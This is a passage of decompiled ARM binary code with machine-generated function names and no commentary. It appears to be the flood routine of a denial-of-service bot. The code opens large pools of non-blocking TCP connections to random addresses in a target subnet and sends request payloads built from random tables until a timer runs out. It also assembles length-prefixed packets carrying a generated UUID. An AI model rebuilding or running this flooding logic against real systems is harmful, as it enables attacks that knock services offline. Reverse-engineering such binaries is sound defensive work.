    uVar3 = (undefined1)((uint)iVar5 >> 8);
    *(byte *)(param_1 + 5) = bVar1;
    *(undefined1 *)(param_1 + 6) = uVar2;
    *(undefined1 *)(param_1 + 7) = uVar3;
    *(char *)(param_1 + 8) = (char)iVar5;
    *(byte *)(param_4 + 5) = bVar1;
    *(undefined1 *)(param_4 + 6) = uVar2;
    *(undefined1 *)(param_4 + 7) = uVar3;
    *(char *)(param_4 + 8) = (char)iVar5;
    param_1 = param_1 + param_3;
    param_4 = param_4 + param_3;
    iVar5 = iVar4;
  } while (iVar4 != param_5 + param_2 * 2);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00017178 @ 00017178
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

int FUN_00017178(undefined4 param_1,int param_2)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int *piVar4;
  int local_20 [4];
  
  iVar1 = FUN_00048d70(2,1,0);
  if (-1 < iVar1) {
    uVar2 = FUN_00043d08(iVar1,3,0);
    FUN_00043d08(iVar1,4,uVar2 | 0x800);
    if (param_2 != 0) {
      local_20[3] = 0;
      local_20[2] = 1;
      FUN_00048c60(iVar1,1,0xd,local_20 + 2,8);
    }
    iVar3 = FUN_000464d0(iVar1,param_1,0x10);
    if ((-1 < iVar3) || (piVar4 = (int *)FUN_00043ca4(), *piVar4 == 0x73)) {
      local_20[3] = 4;
      local_20[2] = iVar1;
      iVar3 = FUN_000490fc(local_20 + 2,1,2000);
      if ((0 < iVar3) && ((local_20[3] & 0x40000U) != 0)) {
        local_20[0] = 0;
        local_20[1] = 4;
        FUN_00046964(iVar1,1,4,local_20,local_20 + 1);
        if (local_20[0] == 0) {
          return iVar1;
        }
      }
    }
    FUN_0004d814(iVar1);
  }
  return -1;
}

// ---------------------------------------------------------
// Function: FUN_0001729c @ 0001729c
// ---------------------------------------------------------

void FUN_0001729c(undefined4 param_1,int param_2,uint param_3)

{
  byte bVar1;
  undefined4 uVar2;
  int iVar3;
  int *piVar4;
  byte *pbVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  byte local_40 [8];
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  uVar2 = DAT_0001741c;
  if ((param_3 & 0xffffff80) == 0) {
    iVar7 = 1;
    local_40[0] = (byte)param_3;
  }
  else {
    pbVar5 = local_40;
    iVar7 = 0;
    uVar6 = param_3;
    do {
      iVar8 = iVar7;
      bVar1 = (byte)uVar6;
      uVar6 = uVar6 >> 7;
      *pbVar5 = bVar1 | 0x80;
      pbVar5 = pbVar5 + 1;
      iVar7 = iVar8 + 1;
    } while ((uVar6 & 0xffffff80) != 0);
    iVar7 = iVar8 + 2;
    local_40[iVar8 + 1] = (byte)uVar6;
    if (iVar7 < 1) goto LAB_00017384;
  }
  iVar8 = 0;
  iVar9 = 0;
  do {
    iVar3 = FUN_00048c0c(param_1,local_40 + iVar8,iVar7 - iVar8,0x4000);
    iVar9 = iVar9 + 1;
    if (iVar3 < 1) {
      if (iVar3 == 0) {
        return;
      }
      piVar4 = (int *)FUN_00043ca4();
      if (*piVar4 != 0xb) {
        return;
      }
      if (iVar9 == 0x32) {
        return;
      }
      local_30 = uVar2;
      local_38 = 0;
      local_34 = 0;
      local_2c = 0;
      FUN_0004d7c0(&local_38);
    }
    else {
      iVar8 = iVar8 + iVar3;
      iVar9 = 0;
    }
  } while (iVar8 < iVar7);
LAB_00017384:
  uVar2 = DAT_0001741c;
  if (0 < (int)param_3) {
    iVar7 = 0;
    iVar8 = 0;
    do {
      iVar9 = FUN_00048c0c(param_1,param_2 + iVar7,param_3 - iVar7,0x4000);
      iVar8 = iVar8 + 1;
      if (iVar9 < 1) {
        if (iVar9 == 0) {
          return;
        }
        piVar4 = (int *)FUN_00043ca4();
        if (*piVar4 != 0xb) {
          return;
        }
        if (iVar8 == 0x32) {
          return;
        }
        local_30 = uVar2;
        local_38 = 0;
        local_34 = 0;
        local_2c = 0;
        FUN_0004d7c0(&local_38);
      }
      else {
        iVar7 = iVar7 + iVar9;
        iVar8 = 0;
      }
    } while (iVar7 < (int)param_3);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00017420 @ 00017420
// ---------------------------------------------------------

void FUN_00017420(undefined4 param_1,int param_2,int param_3)

{
  uint uVar1;
  uint uVar2;
  byte bVar3;
  uint uVar4;
  uint uVar5;
  byte bVar6;
  uint uVar7;
  uint uVar8;
  byte bVar9;
  uint uVar10;
  uint uVar11;
  byte bVar12;
  byte bVar13;
  byte bVar14;
  int iVar15;
  uint uVar16;
  uint uVar17;
  int iVar18;
  byte bVar19;
  byte *pbVar20;
  int iVar21;
  byte local_24c;
  byte local_248;
  byte local_244;
  byte local_240;
  byte local_23c;
  byte local_238;
  byte local_234;
  byte local_230;
  byte local_22c;
  byte local_228 [516];
  
  uVar4 = FUN_0004b000(param_2);
  local_228[0] = 0;
  uVar8 = uVar4;
  if ((uVar4 & 0xffffff80) == 0) {
    iVar15 = 2;
    pbVar20 = local_228 + 1;
  }
  else {
    pbVar20 = local_228;
    iVar15 = 0;
    do {
      iVar21 = iVar15;
      bVar13 = (byte)uVar8;
      uVar8 = uVar8 >> 7;
      pbVar20 = pbVar20 + 1;
      *pbVar20 = bVar13 | 0x80;
      iVar15 = iVar21 + 1;
    } while ((uVar8 & 0xffffff80) != 0);
    iVar15 = iVar21 + 3;
    pbVar20 = local_228 + iVar21 + 2;
  }
  *pbVar20 = (byte)uVar8;
  FUN_0004a5cc(local_228 + iVar15,param_2,uVar4);
  iVar15 = uVar4 + iVar15;
  if (uVar4 == 0) {
    local_22c = 0x76;
    local_230 = 0x54;
    local_234 = 0x32;
    local_238 = 0x10;
    local_244 = 0x3b;
    local_23c = 0xdc;
    local_248 = 0xcd;
    local_240 = 0x98;
    bVar14 = 0xfe;
    bVar6 = 0xba;
    bVar9 = 0x89;
    bVar13 = 0xef;
    bVar19 = 1;
    bVar3 = 0x23;
    bVar12 = 0x45;
    local_24c = 0x67;
  }
  else {
    pbVar20 = (byte *)(param_2 + -1);
    uVar7 = 0;
    uVar10 = DAT_0001777c;
    uVar16 = DAT_00017778;
    uVar17 = DAT_00017774;
    uVar8 = DAT_00017780;
    do {
      pbVar20 = pbVar20 + 1;
      uVar5 = uVar8 ^ (uint)*pbVar20 << ((uVar7 & 3) << 3);
      uVar11 = uVar10 ^ (uVar5 >> 0x1b | uVar5 << 5);
      uVar7 = uVar7 + 1;
      uVar16 = uVar16 + (uVar11 >> 0x13 | uVar11 << 0xd);
      uVar1 = uVar5 << 5;
      uVar8 = uVar5 >> 0x1b | uVar1;
      uVar17 = uVar17 ^ uVar16 + (uVar5 >> 0x1b | uVar5 << 5);
      uVar2 = uVar11 << 0xd;
      uVar10 = uVar11 >> 0x13 | uVar2;
    } while ((int)uVar7 < 0xff && (int)uVar7 < (int)uVar4);
    local_244 = (byte)(uVar10 >> 8) & 0xf | 0x30;
    local_248 = (byte)(uVar2 >> 0x10);
    uVar8 = uVar16 & 0x3fffffff;
    local_240 = (byte)(uVar8 >> 0x18) | 0x80;
    local_23c = (byte)(uVar8 >> 8);
    local_234 = (byte)(uVar17 >> 0x10);
    local_230 = (byte)(uVar17 >> 8);
    local_24c = (byte)(uVar1 >> 0x18);
    local_238 = (byte)(uVar17 >> 0x18);
    bVar13 = (byte)(uVar2 >> 0x18);
    bVar14 = (byte)uVar16;
    local_22c = (byte)uVar17;
    bVar12 = (byte)(uVar1 >> 0x10);
    bVar3 = (byte)(uVar1 >> 8);
    bVar6 = (byte)(uVar8 >> 0x10);
    bVar19 = (byte)(uVar5 >> 0x1b) | (byte)uVar1;
    bVar9 = (byte)(uVar11 >> 0x13);
  }
  if (param_3 == 0x2f8) {
    iVar18 = iVar15 + 2;
    local_228[iVar15] = 0;
    iVar21 = iVar15 + 0x12;
    local_228[iVar15 + 1] = 1;
  }
  else {
    if (4 < param_3 - 0x2f7U) {
      iVar21 = iVar15;
      if (0x2fb < param_3) {
        local_228[iVar15] = local_24c;
        local_228[iVar15 + 7] = bVar9;
        local_228[iVar15 + 8] = local_240;
        local_228[iVar15 + 10] = local_23c;
        local_228[iVar15 + 0xc] = local_238;
        local_228[iVar15 + 2] = bVar3;
        local_228[iVar15 + 0xd] = local_234;
        local_228[iVar15 + 5] = local_248;
        local_228[iVar15 + 0xe] = local_230;
        iVar21 = iVar15 + 0x10;
        local_228[iVar15 + 1] = bVar12;
        local_228[iVar15 + 3] = bVar19;
        local_228[iVar15 + 4] = bVar13;
        local_228[iVar15 + 6] = local_244;
        local_228[iVar15 + 9] = bVar6;
        local_228[iVar15 + 0xb] = bVar14;
        local_228[iVar15 + 0xf] = local_22c;
      }
      goto LAB_0001763c;
    }
    iVar18 = iVar15 + 1;
    iVar21 = iVar15 + 0x11;
    local_228[iVar15] = 1;
  }
  local_228[iVar18] = local_24c;
  local_228[iVar18 + 1] = bVar12;
  local_228[iVar18 + 2] = bVar3;
  local_228[iVar18 + 3] = bVar19;
  local_228[iVar18 + 4] = bVar13;
  local_228[iVar18 + 5] = local_248;
  local_228[iVar18 + 6] = local_244;
  local_228[iVar18 + 7] = bVar9;
  local_228[iVar18 + 8] = local_240;
  local_228[iVar18 + 9] = bVar6;
  local_228[iVar18 + 10] = local_23c;
  local_228[iVar18 + 0xb] = bVar14;
  local_228[iVar18 + 0xc] = local_238;
  local_228[iVar18 + 0xd] = local_234;
  local_228[iVar18 + 0xe] = local_230;
  local_228[iVar18 + 0xf] = local_22c;
LAB_0001763c:
  FUN_0001729c(param_1,local_228,iVar21);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00017784 @ 00017784
// ---------------------------------------------------------

void FUN_00017784(undefined4 param_1,undefined4 param_2,int param_3,undefined4 param_4,
                 undefined4 param_5)

{
  longlong lVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  undefined4 uVar6;
  undefined4 uVar7;
  undefined4 uVar8;
  undefined4 uVar9;
  undefined4 uVar10;
  undefined8 uVar11;
  
  iVar3 = FUN_00048e30();
  iVar2 = DAT_0001791c;
  uVar8 = *(undefined4 *)
           (DAT_00017920 + 0x177c8 +
           (iVar3 + ((int)((longlong)iVar3 * (longlong)DAT_00017918 >> 0x21) - (iVar3 >> 0x1f)) * -9
           ) * 4);
  uVar4 = FUN_00048e30();
  uVar5 = uVar4 & 3;
  if ((int)uVar4 < 1) {
    uVar5 = -(-uVar4 & 3);
  }
  uVar9 = *(undefined4 *)(DAT_00017924 + 0x177e8 + uVar5 * 4);
  uVar11 = FUN_00048e30();
  iVar3 = (int)uVar11;
  lVar1 = (longlong)iVar2 * (longlong)iVar3;
  iVar3 = iVar3 + ((int)((ulonglong)lVar1 >> 0x20) - (iVar3 >> 0x1f)) * -3;
  uVar10 = *(undefined4 *)(DAT_00017928 + 0x17808 + iVar3 * 4);
  iVar3 = FUN_00048e30(iVar3,(int)((ulonglong)uVar11 >> 0x20),(int)lVar1);
  uVar7 = *(undefined4 *)
           (DAT_0001792c + 0x17824 +
           (iVar3 + ((int)((ulonglong)((longlong)iVar3 * (longlong)iVar2) >> 0x20) - (iVar3 >> 0x1f)
                    ) * -3) * 4);
  uVar4 = FUN_00048e30();
  uVar5 = uVar4 & 3;
  if ((int)uVar4 < 1) {
    uVar5 = -(-uVar4 & 3);
  }
  uVar6 = *(undefined4 *)(DAT_00017930 + 0x1785c + uVar5 * 4);
  if (param_3 != 2) {
    if (param_3 != 4) {
      FUN_0004a214(param_1,param_2,DAT_0001793c + 0x17890,param_5,DAT_00017938 + 0x17884,param_4,
                   DAT_00017934 + 0x17888,uVar7,uVar6,uVar8,uVar9,uVar10);
      return;
    }
    FUN_0004a214(param_1,param_2,DAT_00017948 + 0x178c8,param_5,DAT_00017944 + 0x178bc,param_4,
                 DAT_00017940 + 0x178c0,uVar7,uVar6,uVar8,uVar9,uVar10);
    return;
  }
  FUN_0004a214(param_1,param_2,DAT_00017954 + 0x17900,param_5,DAT_00017950 + 0x178f4,param_4,
               DAT_0001794c + 0x178f8,uVar7,uVar6,uVar8,uVar9,uVar10);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00017958 @ 00017958
// ---------------------------------------------------------

undefined4 FUN_00017958(undefined4 param_1,uint param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  int iVar4;
  int *piVar5;
  int extraout_r1;
  uint uVar6;
  undefined1 auStack_418 [1028];
  
  if (param_2 == 0) {
    param_2 = 1;
  }
  uVar2 = FUN_00042690(param_2);
  uVar3 = FUN_00048e30();
  FUN_00042624(uVar3,uVar2);
  uVar6 = 1;
  iVar4 = extraout_r1;
  while ((uVar1 = uVar6 << 1, 0 < iVar4 || ((param_2 & uVar6) == 0))) {
    uVar6 = uVar1 & 0xff;
    if ((uVar1 & param_2) != 0) {
      iVar4 = iVar4 + -1;
    }
  }
  iVar4 = FUN_00017784(auStack_418,0x400,uVar6,param_3,param_4);
  if ((-1 < iVar4) &&
     ((iVar4 = FUN_00048c0c(param_1,auStack_418,iVar4,DAT_00017a28), 0 < iVar4 ||
      (piVar5 = (int *)FUN_00043ca4(), *piVar5 == 0xb)))) {
    return 0;
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_00017a2c @ 00017a2c
// ---------------------------------------------------------

undefined4 FUN_00017a2c(int param_1)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  uint uVar9;
  uint uVar10;
  undefined4 uVar11;
  uint uVar12;
  int iVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  int iVar18;
  char cVar19;
  int *piVar20;
  int *piVar21;
  undefined4 uVar22;
  undefined4 uVar23;
  undefined4 uVar24;
  undefined1 *puVar25;
  int iVar26;
  longlong lVar27;
  undefined8 uVar28;
  int local_c198;
  int local_c190;
  int local_c16c;
  undefined1 local_c160 [4];
  undefined1 local_c15c [4];
  uint local_c158 [2];
  undefined4 local_c150;
  undefined4 local_c14c;
  undefined4 local_c148;
  undefined4 local_c144;
  uint local_c140 [4096];
  undefined4 local_8140;
  undefined4 local_813c;
  undefined4 uStack_8138;
  undefined4 uStack_8134;
  int local_4140;
  undefined4 local_413c;
  undefined4 local_4138;
  undefined4 local_4134;
  undefined1 auStack_4040 [16388];
  
  local_c144 = 0;
  local_c148 = 0;
  local_c150 = CONCAT22(*(undefined2 *)(param_1 + 2),2);
  local_c14c = *(undefined4 *)(param_1 + 4);
  if (*(char *)(param_1 + 0x11ac) == '\0') {
    iVar26 = FUN_00046a84();
  }
  else {
    iVar26 = param_1 + 0x11ac;
  }
  if (*(char *)(param_1 + 0x12ac) == '\0') {
    iVar17 = DAT_00018914 + 0x17e18;
  }
  else {
    iVar17 = param_1 + 0x12ac;
  }
  iVar13 = *(int *)(param_1 + 0x13b4);
  uVar8 = *(uint *)(param_1 + 0x1100);
  uVar9 = *(uint *)(param_1 + 0x1104) & ~((int)*(uint *)(param_1 + 0x1104) >> 0x1f);
  local_c190 = iVar13;
  if (iVar13 < 1) {
    local_c190 = 0x40;
  }
  cVar19 = *(char *)(param_1 + 0x22);
  uVar10 = uVar8 & ~((int)uVar8 >> 0x1f);
  if ((0 < iVar13) && (0x3fff < local_c190)) {
    local_c190 = 0x4000;
  }
  lVar27 = FUN_0004d7e4(0);
  uVar14 = *(uint *)(param_1 + 0x10);
  if (uVar14 == 0) {
    uVar14 = 0x1e;
  }
  uVar15 = (uint)(lVar27 + (ulonglong)uVar14);
  iVar13 = (int)(lVar27 + (ulonglong)uVar14 >> 0x20);
  if (*(int *)(param_1 + 0x13b0) == 0) {
    iVar2 = FUN_000440f4(0x4000,4);
    if (iVar2 == 0) {
      return 0;
    }
    if (cVar19 == '\0') {
      cVar19 = '\x01';
    }
    local_c140[0] = 0;
    local_c140[1] = 0;
    local_c140[2] = 0;
    local_c140[3] = 0;
    if (*(char *)(param_1 + 0x28) == '\x1f') {
      local_c158[0] = FUN_00048104(*(undefined4 *)(param_1 + 0x24));
      local_c158[0] = local_c158[0] & 0xfffffffe;
      local_c158[1] = FUN_00048104(*(undefined4 *)(param_1 + 0x24));
      local_c158[1] = local_c158[1] | 1;
      local_8140 = local_c150;
      local_813c = local_c14c;
      uStack_8138 = local_c148;
      uStack_8134 = local_c144;
      if (*(char *)(param_1 + 0x14) == '\0') goto LAB_000185cc;
      local_c198 = 0;
      do {
        uVar28 = FUN_0004d7e4(0);
        iVar3 = (int)((ulonglong)uVar28 >> 0x20);
        uVar14 = (uint)uVar28;
        if ((int)(iVar3 - (iVar13 + (uint)(uVar14 < uVar15))) < 0 ==
            (SBORROW4(iVar3,iVar13) != SBORROW4(iVar3 - iVar13,(uint)(uVar14 < uVar15)))) break;
        if (0 < (int)uVar8) {
          uVar7 = uVar10;
          if ((int)uVar10 < (int)uVar9) {
            uVar11 = FUN_00048e30(uVar14);
            FUN_00042624(uVar11,(uVar9 + 1) - uVar10);
            uVar7 = extraout_r1_04 + uVar10;
          }
          FUN_0004db14(uVar7);
        }
        if (local_c198 < local_c190) {
          uVar7 = FUN_00048e30();
          uVar14 = uVar7 & 1;
          if ((int)uVar7 < 0) {
            uVar14 = -uVar14;
          }
          local_813c = FUN_00046a4c(local_c158[uVar14]);
          iVar3 = FUN_00017178(&local_8140,*(undefined4 *)(param_1 + 0x13cc));
          if (-1 < iVar3) {
            *(int *)(iVar2 + local_c198 * 4) = iVar3;
            local_c198 = local_c198 + 1;
            goto LAB_000187ac;
          }
          if (local_c198 != 0) goto LAB_000187ac;
        }
        else {
LAB_000187ac:
          iVar3 = 0;
          do {
            iVar18 = *(int *)(iVar2 + iVar3 * 4);
            if (0 < iVar18) {
              iVar6 = 500;
              do {
                iVar4 = FUN_00017958(iVar18,cVar19,iVar26,iVar17);
                if (iVar4 < 0) {
                  FUN_0004d814();
                  iVar18 = local_c198 + -1;
                  *(undefined4 *)(iVar2 + iVar3 * 4) = *(undefined4 *)(iVar2 + iVar18 * 4);
                  uVar7 = FUN_00048e30();
                  uVar14 = uVar7 & 1;
                  if ((int)uVar7 < 0) {
                    uVar14 = -uVar14;
                  }
                  local_813c = FUN_00046a4c(local_c158[uVar14]);
                  iVar6 = FUN_00017178(&local_8140,*(undefined4 *)(param_1 + 0x13cc));
                  if (-1 < iVar6) {
                    *(int *)(iVar2 + iVar18 * 4) = iVar6;
                    iVar18 = local_c198;
                  }
                  goto LAB_00018868;
                }
                FUN_0004813c(iVar18,&local_4140,0x1000,0x40);
                iVar6 = iVar6 + -1;
              } while (iVar6 != 0);
            }
            iVar3 = iVar3 + 1;
            iVar18 = local_c198;
LAB_00018868:
            local_c198 = iVar18;
          } while (iVar3 < local_c198);
        }
      } while (*(char *)(param_1 + 0x14) != '\0');
    }
    else if (*(char *)(param_1 + 0x28) == '\0') {
      local_c198 = 0;
      while (*(char *)(param_1 + 0x14) != '\0') {
        uVar28 = FUN_0004d7e4(0);
        iVar3 = (int)((ulonglong)uVar28 >> 0x20);
        uVar14 = (uint)uVar28;
        if ((int)(iVar3 - (iVar13 + (uint)(uVar14 < uVar15))) < 0 ==
            (SBORROW4(iVar3,iVar13) != SBORROW4(iVar3 - iVar13,(uint)(uVar14 < uVar15)))) break;
        if (0 < (int)uVar8) {
          uVar7 = uVar10;
          if ((int)uVar10 < (int)uVar9) {
            uVar11 = FUN_00048e30(uVar14);
            FUN_00042624(uVar11,(uVar9 + 1) - uVar10);
            uVar7 = extraout_r1_01 + uVar10;
          }
          FUN_0004db14(uVar7);
        }
        if (local_c198 < local_c190) {
          iVar3 = FUN_00017178(&local_c150,*(undefined4 *)(param_1 + 0x13cc));
          if (-1 < iVar3) {
            *(int *)(iVar2 + local_c198 * 4) = iVar3;
            local_c198 = local_c198 + 1;
            goto LAB_00018254;
          }
          if (local_c198 != 0) goto LAB_00018254;
        }
        else {
LAB_00018254:
          iVar3 = 0;
          do {
            iVar18 = *(int *)(iVar2 + iVar3 * 4);
            if (0 < iVar18) {
              iVar6 = 500;
              do {
                iVar4 = FUN_00017958(iVar18,cVar19,iVar26,iVar17);
                if (iVar4 < 0) {
                  FUN_0004d814();
                  iVar18 = local_c198 + -1;
                  *(undefined4 *)(iVar2 + iVar3 * 4) = *(undefined4 *)(iVar2 + iVar18 * 4);
                  iVar6 = FUN_00017178(&local_c150,*(undefined4 *)(param_1 + 0x13cc));
                  if (-1 < iVar6) {
                    *(int *)(iVar2 + iVar18 * 4) = iVar6;
                    iVar18 = local_c198;
                  }
                  goto LAB_000182e8;
                }
                FUN_0004813c(iVar18,&local_4140,0x1000,0x40);
                iVar6 = iVar6 + -1;
              } while (iVar6 != 0);
            }
            iVar3 = iVar3 + 1;
            iVar18 = local_c198;
LAB_000182e8:
            local_c198 = iVar18;
          } while (iVar3 < local_c198);
        }
        uVar28 = FUN_0004d7e4(0);
        if ((int)(uint)((uint)uVar28 == local_c140[0]) <=
            (int)((int)((ulonglong)uVar28 >> 0x20) -
                 (local_c140[1] + ((uint)uVar28 < local_c140[0])))) {
          if (local_c198 != 0) {
            iVar3 = 0;
            do {
              while( true ) {
                iVar18 = *(int *)(iVar2 + iVar3 * 4);
                if ((0 < iVar18) && (iVar6 = FUN_0004813c(iVar18,&local_4140,1,0x42), iVar6 == 0))
                break;
                iVar3 = iVar3 + 1;
                if (local_c198 <= iVar3) goto LAB_000183a8;
              }
              local_c198 = local_c198 + -1;
              FUN_0004d814(iVar18);
              *(undefined4 *)(iVar2 + iVar3 * 4) = *(undefined4 *)(iVar2 + local_c198 * 4);
              *(undefined4 *)(iVar2 + local_c198 * 4) = 0;
            } while (iVar3 < local_c198);
          }
LAB_000183a8:
          FUN_0004d770(local_c140,0);
        }
      }
    }
    else {
      uVar7 = FUN_00048104(*(undefined4 *)(param_1 + 0x24));
      uVar14 = -1 << (0x20 - *(byte *)(param_1 + 0x28) & 0xff);
      uVar16 = uVar7 & uVar14;
      uVar7 = ~uVar14 | uVar7;
      local_8140 = local_c150;
      local_813c = local_c14c;
      uStack_8138 = local_c148;
      uStack_8134 = local_c144;
      if (*(char *)(param_1 + 0x14) == '\0') goto LAB_000185cc;
      local_c198 = 0;
      do {
        uVar28 = FUN_0004d7e4(0);
        iVar3 = (int)((ulonglong)uVar28 >> 0x20);
        uVar14 = (uint)uVar28;
        if ((int)(iVar3 - (iVar13 + (uint)(uVar14 < uVar15))) < 0 ==
            (SBORROW4(iVar3,iVar13) != SBORROW4(iVar3 - iVar13,(uint)(uVar14 < uVar15)))) break;
        if (0 < (int)uVar8) {
          uVar5 = uVar10;
          if ((int)uVar10 < (int)uVar9) {
            uVar11 = FUN_00048e30(uVar14);
            FUN_00042624(uVar11,(uVar9 + 1) - uVar10);
            uVar5 = extraout_r1_03 + uVar10;
          }
          FUN_0004db14(uVar5);
        }
        if (local_c198 < local_c190) {
          uVar11 = FUN_00048e30();
          FUN_000423e4(uVar11,(uVar7 - 1) - uVar16);
          local_813c = FUN_00046a4c(extraout_r1_02 + uVar16 + 1);
          iVar3 = FUN_00017178(&local_8140,*(undefined4 *)(param_1 + 0x13cc));
          if (-1 < iVar3) {
            *(int *)(iVar2 + local_c198 * 4) = iVar3;
            local_c198 = local_c198 + 1;
            goto LAB_000184bc;
          }
          if (local_c198 != 0) goto LAB_000184bc;
        }
        else {
LAB_000184bc:
          iVar3 = 0;
          do {
            iVar18 = *(int *)(iVar2 + iVar3 * 4);
            if (0 < iVar18) {
              iVar6 = 500;
              do {
                iVar4 = FUN_00017958(iVar18,cVar19,iVar26,iVar17);
                if (iVar4 < 0) {
                  FUN_0004d814();
                  iVar18 = local_c198 + -1;
                  *(undefined4 *)(iVar2 + iVar3 * 4) = *(undefined4 *)(iVar2 + iVar18 * 4);
                  uVar11 = FUN_00048e30();
                  FUN_000423e4(uVar11,(uVar7 - 1) - uVar16);
                  local_813c = FUN_00046a4c(extraout_r1_00 + uVar16 + 1);
                  iVar6 = FUN_00017178(&local_8140,*(undefined4 *)(param_1 + 0x13cc));
                  if (-1 < iVar6) {
                    *(int *)(iVar2 + iVar18 * 4) = iVar6;
                    iVar18 = local_c198;
                  }
                  goto LAB_0001857c;
                }
                FUN_0004813c(iVar18,&local_4140,0x1000,0x40);
                iVar6 = iVar6 + -1;
              } while (iVar6 != 0);
            }
            iVar3 = iVar3 + 1;
            iVar18 = local_c198;
LAB_0001857c:
            local_c198 = iVar18;
          } while (iVar3 < local_c198);
        }
      } while (*(char *)(param_1 + 0x14) != '\0');
    }
    if (local_c198 != 0) {
      piVar20 = (int *)(iVar2 + -4);
      iVar26 = 0;
      do {
        piVar20 = piVar20 + 1;
        iVar26 = iVar26 + 1;
        if (0 < *piVar20) {
          FUN_0004d814();
        }
      } while (local_c198 != iVar26);
    }
LAB_000185cc:
    thunk_FUN_00044ac8(iVar2);
    return 0;
  }
  local_c16c = *(int *)(param_1 + 0x13b4);
  if (local_c16c < 1) {
    local_c16c = 1000;
  }
  else if (0x3fff < local_c16c) {
    local_c16c = 0x4000;
  }
  iVar2 = FUN_000440f4(local_c16c,4);
  iVar3 = FUN_000440f4(local_c16c,4);
  if (iVar3 == 0 || iVar2 == 0) goto LAB_00017de8;
  if ((*(byte *)(param_1 + 0x22) & 2) == 0) {
    if ((*(byte *)(param_1 + 0x22) & 4) == 0) {
      uVar11 = 1;
    }
    else {
      uVar11 = 4;
    }
    uVar14 = FUN_00017784(local_c140,0x4000,uVar11,iVar26,iVar17);
LAB_00017bc0:
    if ((int)uVar14 < 0x4001) {
      if ((int)uVar14 < 1) goto LAB_000183f4;
    }
    else {
      uVar14 = 0x4000;
    }
    uVar16 = uVar14;
    do {
      uVar7 = uVar16;
      FUN_0004a5cc((int)&local_8140 + (uVar7 - uVar14),local_c140,uVar14);
      uVar16 = uVar7 + uVar14;
    } while (uVar7 + uVar14 < 0x4001);
  }
  else {
    iVar6 = FUN_00048e30();
    iVar18 = DAT_0001891c;
    iVar4 = iVar6 + ((int)((longlong)iVar6 * (longlong)DAT_00018918 >> 0x2a) - (iVar6 >> 0x1f)) *
                    -0x1601 + 0x200;
    iVar6 = FUN_00048e30();
    uVar11 = *(undefined4 *)
              (DAT_00018924 + 0x17e6c +
              (iVar6 + ((int)((longlong)iVar6 * (longlong)DAT_00018920 >> 0x21) - (iVar6 >> 0x1f)) *
                       -9) * 4);
    uVar7 = FUN_00048e30();
    uVar14 = uVar7 & 3;
    if ((int)uVar7 < 1) {
      uVar14 = -(-uVar7 & 3);
    }
    uVar23 = *(undefined4 *)(DAT_00018928 + 0x17e8c + uVar14 * 4);
    uVar28 = FUN_00048e30();
    iVar6 = (int)uVar28;
    lVar27 = (longlong)iVar18 * (longlong)iVar6;
    iVar6 = iVar6 + ((int)((ulonglong)lVar27 >> 0x20) - (iVar6 >> 0x1f)) * -3;
    uVar24 = *(undefined4 *)(DAT_0001892c + 0x17eac + iVar6 * 4);
    uVar28 = FUN_00048e30(iVar6,(int)((ulonglong)uVar28 >> 0x20),(int)lVar27);
    iVar6 = (int)uVar28;
    lVar27 = (longlong)iVar18 * (longlong)iVar6;
    iVar6 = iVar6 + ((int)((ulonglong)lVar27 >> 0x20) - (iVar6 >> 0x1f)) * -3;
    uVar22 = *(undefined4 *)(DAT_00018930 + 0x17ecc + iVar6 * 4);
    uVar7 = FUN_00048e30(iVar6,(int)((ulonglong)uVar28 >> 0x20),(int)lVar27);
    uVar14 = uVar7 & 3;
    if ((int)uVar7 < 1) {
      uVar14 = -(-uVar7 & 3);
    }
    uVar14 = FUN_0004a214(local_c140,0x4000,DAT_00018940 + 0x17f38,iVar17,DAT_0001893c + 0x17f2c,
                          iVar26,DAT_00018938 + 0x17f20,uVar22,
                          *(undefined4 *)(DAT_00018934 + 0x17f0c + uVar14 * 4),uVar11,uVar23,uVar24,
                          iVar4);
    iVar17 = DAT_00018948;
    if (uVar14 < 0x4000) {
      iVar18 = 0x4000 - uVar14;
      if (iVar4 <= iVar18) {
        iVar18 = iVar4;
      }
      if (0 < iVar18) {
        puVar25 = (undefined1 *)((int)local_c140 + (uVar14 - 1));
        iVar6 = DAT_00018944 + 0x17f84;
        do {
          iVar4 = FUN_00048e30();
          puVar25 = puVar25 + 1;
          *puVar25 = *(undefined1 *)
                      (iVar6 + iVar4 + ((int)((longlong)iVar17 * (longlong)iVar4 >> 0x25) -
                                       (iVar4 >> 0x1f)) * -0x45);
        } while (puVar25 != (undefined1 *)((int)&local_c144 + iVar18 + uVar14 + 3));
      }
      uVar14 = uVar14 + iVar18;
      goto LAB_00017bc0;
    }
LAB_000183f4:
    uVar7 = 0;
  }
  if (*(char *)(param_1 + 0x14) != '\0') {
    iVar17 = 0;
    do {
      uVar28 = FUN_0004d7e4(0);
      iVar18 = (int)((ulonglong)uVar28 >> 0x20);
      uVar14 = (uint)uVar28;
      if ((int)(iVar18 - (iVar13 + (uint)(uVar14 < uVar15))) < 0 ==
          (SBORROW4(iVar18,iVar13) != SBORROW4(iVar18 - iVar13,(uint)(uVar14 < uVar15)))) break;
      if (0 < (int)uVar8) {
        uVar16 = uVar10;
        if ((int)uVar10 < (int)uVar9) {
          uVar11 = FUN_00048e30(uVar14);
          FUN_00042624(uVar11,(uVar9 + 1) - uVar10);
          uVar16 = extraout_r1 + uVar10;
        }
        FUN_0004db14(uVar16);
      }
      if (iVar17 < local_c16c) {
        iVar18 = FUN_00048d70(2,1,0);
        if (-1 < iVar18) {
          uVar14 = FUN_00043d08(iVar18,3,0);
          FUN_00043d08(iVar18,4,uVar14 | 0x800);
